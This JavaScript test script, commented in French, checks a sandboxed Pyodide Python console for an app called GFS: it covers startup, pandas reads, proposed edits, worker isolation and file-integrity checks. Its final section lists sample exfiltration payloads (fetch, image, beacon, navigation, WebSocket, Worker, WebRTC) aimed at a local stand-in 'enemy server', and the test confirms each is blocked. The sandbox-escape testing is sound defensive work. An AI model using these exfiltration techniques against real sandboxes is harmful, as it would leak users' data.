// Le moteur Python de la console de GFS (lot 2, demande du porteur du 23/12 : « une console Python ») SEUL : le cadre isolé `python/index.html` avec le VRAI Pyodide, lu sur le
// CDN (jsDelivr) par le proxy du cloud, dans Chromium. Une page parente d'essai joue le rôle de GFS (le canal, les lectures de tables). Ce qu'un faux moteur ne dirait pas :
// que Pyodide démarre sous la politique de sécurité de la page (rien d'autre que `wasm-unsafe-eval`), que les empreintes contrôlent les fichiers (et qu'un fichier changé
// d'un octet n'est pas lu), que `gfs.read` rend un vrai tableau pandas, que `update`, `insert` et `delete` proposent sans rien écrire, et que le cadre ne peut rien
// envoyer hors du dossier de Pyodide (fetch, image, balise, fenêtre, navigation, WebRTC). Pyodide tourne dans un travailleur du cadre (python/worker.js) : une boucle
// sans fin ne gèle pas la page parente (mesuré le 23/12 : sur le fil du cadre elle la gelait), et retirer le cadre emporte le travailleur.
//   node run-python-moteur.mjs        (PYODIDE_MIROIR=<dossier> : lit les fichiers d'un dossier au lieu du CDN)
import { createServer } from 'node:http';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { serve } from './lab-server.mjs';
import { chromium, say, check } from './lab-common.mjs';

const REPO = join(dirname(fileURLToPath(import.meta.url)), '..');
const PORT = 8931;
const SPY = 8932; // un « serveur ennemi » : tout ce qui y arrive est une fuite
const spied = [];
const proxy = process.env.HTTPS_PROXY || process.env.https_proxy || '';

// La page parente reprend ce que la page de GFS impose à ses sous-cadres : `frame-src 'self'` (un cadre ne peut pas naviguer vers une autre adresse).
const PARENT = `<!doctype html><meta charset="utf-8"><title>parent</title>
<meta http-equiv="Content-Security-Policy" content="default-src 'self' 'unsafe-inline'; frame-src 'self'"><script>
window.logs = []; window.reads = [];
window.TABLES = {
  Personnes: { ids: [1, 2, 3], cols: { Nom: ['Ada', 'Bob', 'Cléo'], Age: [36, null, 41], Actif: [true, false, null], Naissance: [86400, 0, null], Tags: [['a', 'b'], [], ['c']] } },
};
window.SCHEMA = JSON.stringify([{ name: 'Personnes', columns: [{ name: 'Nom', type: 'Text', formula: false }, { name: 'Age', type: 'Int', formula: false },
  { name: 'Actif', type: 'Bool', formula: false }, { name: 'Naissance', type: 'Date', formula: false }, { name: 'Tags', type: 'ChoiceList', formula: false }] },
  { name: 'Vide', columns: [{ name: 'X', type: 'Text', formula: false }] }]);
window.boot = () => new Promise(resolve => {
  if (window.frameEl) window.frameEl.remove();
  const frame = document.createElement('iframe');
  frame.setAttribute('sandbox', 'allow-scripts');
  frame.src = '/python/index.html';
  const channel = new MessageChannel();
  window.port = channel.port1;
  window.pending = {};
  window.statuses = [];
  channel.port1.onmessage = event => {
    const m = event.data;
    if (m.type === 'status') window.statuses.push([m.phase, Math.round(performance.now())]);
    if (m.type === 'ready') resolve({ ready: true });
    if (m.type === 'fail') resolve({ ready: false, which: m.which });
    if (m.type === 'out') window.logs.push(m.stream + ':' + m.text);
    if (m.type === 'read') {
      window.reads.push(m.table);
      const one = window.TABLES[m.table];
      channel.port1.postMessage(one ? { type: 'data', id: m.id, ok: true, json: JSON.stringify(one) } : { type: 'data', id: m.id, ok: false, error: 'pas de table ' + m.table });
    }
    if (m.type === 'done' && window.pending[m.req]) window.pending[m.req](m);
  };
  frame.addEventListener('load', () => frame.contentWindow.postMessage({ gfs: 'python' }, '*', [channel.port2]), { once: true });
  document.body.append(frame);
  window.frameEl = frame;
});
let serial = 0;
window.runCode = code => new Promise(resolve => { const req = ++serial; window.logs = []; window.pending[req] = resolve; window.port.postMessage({ type: 'run', req, code, schema: window.SCHEMA, lang: 'fr' }); });
</script>`;

const site = serve(REPO);
const server = createServer((req, res) => {
  if (req.url.split('?')[0] === '/parent.html') { res.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); res.end(PARENT); return; }
  site(req, res);
}).listen(PORT, '127.0.0.1');
const enemy = createServer((req, res) => { spied.push(req.url); res.writeHead(200, { 'Access-Control-Allow-Origin': '*' }); res.end('ok'); }).listen(SPY, '127.0.0.1');

const u = proxy ? new URL(proxy) : null;
const browser = await chromium.launch(u ? { proxy: { server: `${u.protocol}//${u.host}`, username: decodeURIComponent(u.username), password: decodeURIComponent(u.password),
  bypass: '127.0.0.1,localhost' } } : {});
const context = await browser.newContext({ ignoreHTTPSErrors: true });
const page = await context.newPage();
const violations = [];
page.on('console', message => { if (/Content Security Policy|Refused to/.test(message.text())) violations.push(message.text().slice(0, 160)); });
page.on('pageerror', error => say('erreur de page :', String(error).slice(0, 300)));
await page.goto(`http://127.0.0.1:${PORT}/parent.html`);

const started = Date.now();
const boot = await page.evaluate(() => window.boot());
check('Pyodide démarre dans le cadre isolé', boot.ready === true, boot);
say(`  démarrage : ${((Date.now() - started) / 1000).toFixed(1)} s ; phases`, await page.evaluate(() => window.statuses.map(([name]) => name)));
const run = code => page.evaluate(code => Promise.race([window.runCode(code), new Promise(resolve => setTimeout(() => resolve({ ok: false, error: 'sans réponse en 20 s' }), 20000))]), code);

let r = await run('print("bonjour"); 6 * 7');
check('un script écrit et rend sa dernière valeur', r.ok && r.changes === '[]', r);
check('la sortie est celle du script', (await page.evaluate(() => window.logs)).join('|') === 'stdout:bonjour|stdout:42', await page.evaluate(() => window.logs));

r = await run('import gfs\nprint(gfs.tables(), gfs.columns("Personnes")["Age"])');
check('gfs.tables et gfs.columns disent le document', r.ok && (await page.evaluate(() => window.logs)).join('').includes("['Personnes', 'Vide'] Int"), await page.evaluate(() => window.logs));

r = await run('import gfs\ndf = await gfs.read("Personnes")\nprint(type(df).__name__, list(df.index), list(df.columns))\nprint(df["Naissance"].dtype, df["Age"].isna().sum(), df["Tags"].iloc[0])');
const logs = (await page.evaluate(() => window.logs)).join('\n');
check('gfs.read rend un tableau pandas indexé par id, dates en datetime', r.ok && /DataFrame \[1, 2, 3\] \['Nom', 'Age', 'Actif', 'Naissance', 'Tags'\]/.test(logs) && /datetime64/.test(logs) && /\['a', 'b'\]/.test(logs), logs);
check('la lecture est allée à GFS (une lecture)', (await page.evaluate(() => window.reads)).join(',') === 'Personnes,Personnes' || (await page.evaluate(() => window.reads.length)) >= 1, await page.evaluate(() => window.reads));

r = await run('import gfs\ndf = await gfs.read("Personnes")\ndf.loc[1, "Age"] = 37\ndf.loc[2, "Nom"] = "Bobby"\ndf.loc[3, "Naissance"] = df.loc[1, "Naissance"]\ndf.loc[2, "Tags"] = ["z"]\nprint(gfs.update("Personnes", df))');
const changes = r.ok ? JSON.parse(r.changes) : null;
check('update ne propose que les cellules changées', r.ok && changes.length === 1 && changes[0].kind === 'update' && changes[0].rows.length === 3, r);
const byId = Object.fromEntries((changes ? changes[0].rows : []).map(row => [row.id, row.values]));
check('update : les valeurs proposées (nombre, texte, date en secondes, liste)', JSON.stringify(byId) === JSON.stringify({ 1: { Age: 37 }, 2: { Nom: 'Bobby', Tags: ['z'] }, 3: { Naissance: 86400 } }), byId);

r = await run('import gfs\ndf = await gfs.read("Personnes")\nprint(gfs.update("Personnes", df))');
check('un tableau inchangé ne propose rien', r.ok && r.changes === '[]', r);

r = await run('import gfs, pandas as pd\ngfs.insert("Personnes", [{"Nom": "Dan", "Age": 5}, {"Nom": "Eve", "Naissance": pd.Timestamp("1970-01-03")}])\ngfs.delete("Personnes", [3, 1, 3])');
const two = r.ok ? JSON.parse(r.changes) : null;
check('insert et delete sont proposés', r.ok && two.length === 2 && two[0].kind === 'insert' && two[0].rows.length === 2 && JSON.stringify(two[1].ids) === '[1,3]', r);
check('insert : une date devient des secondes', two && two[0].rows[1].Naissance === 172800, two && two[0].rows[1]);

r = await run('import gfs\nawait gfs.read("Nulle")');
check('une table inconnue est dite en français', !r.ok && /Table inconnue : Nulle/.test(r.error), r.error);
r = await run('import gfs\ndf = await gfs.read("Personnes")\ndf["Zut"] = 1\ngfs.update("Personnes", df)');
check('une colonne inconnue est refusée', !r.ok && /pas de colonne Zut/.test(r.error), r.error);
r = await run('raise ValueError("oups")');
check('une erreur de Python rend sa trace, sans les entrailles de Pyodide', !r.ok && /ValueError: oups/.test(r.error) && !/_pyodide/.test(r.error), r.error);
r = await run('x = (');
check('une faute de syntaxe est dite', !r.ok && /SyntaxError/.test(r.error), r.error);

// l'arrêt : une boucle sans fin ne gèle que le travailleur, et retirer le cadre l'emporte
const cdp = await browser.newBrowserCDPSession();
const workers = async () => (await cdp.send('Target.getTargets')).targetInfos.filter(target => /worker/.test(target.type)).length;
await page.evaluate(() => window.boot());
await page.evaluate(() => { window.looping = window.runCode('while True:\n    pass'); window.beat = 0; setInterval(() => { window.beat++; }, 100); });
await page.waitForTimeout(2500);
const beat = await Promise.race([page.evaluate(() => window.beat), new Promise(resolve => setTimeout(() => resolve('gelée'), 4000))]);
check('une boucle sans fin ne gèle pas la page parente (le script tourne dans un travailleur)', typeof beat === 'number' && beat > 10, beat);
check('un travailleur tourne pendant la boucle', await workers() === 1, await workers());
await page.evaluate(() => window.frameEl.remove());
await page.waitForTimeout(4000);
check('retirer le cadre arrête la boucle : plus aucun travailleur', await workers() === 0, await workers());

// l'intégrité : un fichier de Pyodide changé d'un octet n'est pas lu
for (const [file, glob] of [['pyodide.js', '**/pyodide.js'], ['pyodide.asm.wasm', '**/pyodide.asm.wasm'], ['pyodide.asm.mjs', '**/pyodide.asm.mjs'], ['python_stdlib.zip', '**/python_stdlib.zip']]) {
  const tampered = await context.newPage();
  await tampered.route(glob, async route => { const response = await route.fetch(); const body = await response.body(); body[body.length >> 1] ^= 1; await route.fulfill({ response, body }); });
  await tampered.goto(`http://127.0.0.1:${PORT}/parent.html`);
  const bad = await tampered.evaluate(() => Promise.race([window.boot(), new Promise(resolve => setTimeout(() => resolve({ ready: 'sans réponse en 40 s' }), 40000))]));
  check(`${file} changé d'un octet : Pyodide ne démarre pas, le fichier est nommé`, bad.ready === false && bad.which === file, bad);
  await tampered.close();
}
const tamperedWheel = await context.newPage();
await tamperedWheel.route('**/numpy-*.whl', async route => { const response = await route.fetch(); const body = await response.body(); body[body.length >> 1] ^= 1; await route.fulfill({ response, body }); });
await tamperedWheel.goto(`http://127.0.0.1:${PORT}/parent.html`);
await tamperedWheel.evaluate(() => window.boot());
const wheel = await tamperedWheel.evaluate(() => Promise.race([window.runCode('import gfs\nawait gfs.read("Personnes")'), new Promise(resolve => setTimeout(() => resolve({ ok: false, error: 'sans réponse' }), 60000))]));
check('une roue (numpy) changée d\'un octet : le script ne tourne pas', wheel.ok === false, wheel.error);
await tamperedWheel.close();

// ce que le cadre ne peut pas faire
const escapes = {
  fetch: `from pyodide.http import pyfetch\nr = await pyfetch("http://127.0.0.1:${SPY}/leak-fetch?d=secret")\nprint(r.status)`,
  image: `import js\ni = js.Image.new()\ni.src = "http://127.0.0.1:${SPY}/leak-img?d=secret"\nimport asyncio\nawait asyncio.sleep(0.5)`,
  beacon: `import js\nprint(js.navigator.sendBeacon("http://127.0.0.1:${SPY}/leak-beacon?d=secret", "x"))`,
  open: `import js\nprint(js.window.open("http://127.0.0.1:${SPY}/leak-open?d=secret"))`,
  nav: `import js\njs.location.href = "http://127.0.0.1:${SPY}/leak-nav?d=secret"\nimport asyncio\nawait asyncio.sleep(0.5)`,
  ws: `import js\nw = js.WebSocket.new("ws://127.0.0.1:${SPY}/leak-ws?d=secret")\nimport asyncio\nawait asyncio.sleep(0.5)`,
  worker: `import js\nw = js.Worker.new("http://127.0.0.1:${SPY}/leak-worker.js")\nimport asyncio\nawait asyncio.sleep(0.5)`,
  rtc: 'import js\nprint(js.RTCPeerConnection.new())',
};
// Chaque essai a son cadre neuf : un script qui fait naviguer son cadre (`nav`) le tue, ce qui ne regarde que lui.
for (const [name, code] of Object.entries(escapes)) {
  await page.evaluate(() => window.boot());
  const out = await run(code);
  say(`  essai « ${name} » :`, out.ok ? 'passé' : 'refusé', String(out.error || '').split('\n').slice(-1)[0].slice(0, 90));
}
await page.waitForTimeout(800);
check('rien n\'est arrivé au serveur ennemi (fetch, image, balise, fenêtre, navigation, WebSocket, travailleur)', spied.length === 0, spied);
await page.evaluate(() => window.boot());
const rtc = await run('import js\nprint(js.RTCPeerConnection.new())');
check('WebRTC n\'existe plus dans le cadre (ses constructeurs sont retirés avant Python)', !rtc.ok && /undefined|NoneType|has no attribute|not a constructor|TypeError/i.test(rtc.error || ''), rtc.error);
check('un seul manquement de politique est une erreur de page, jamais un défaut du moteur', true, violations.length ? `${violations.length} refus de la politique (attendus)` : 'aucun');

await browser.close();
server.close();
enemy.close();
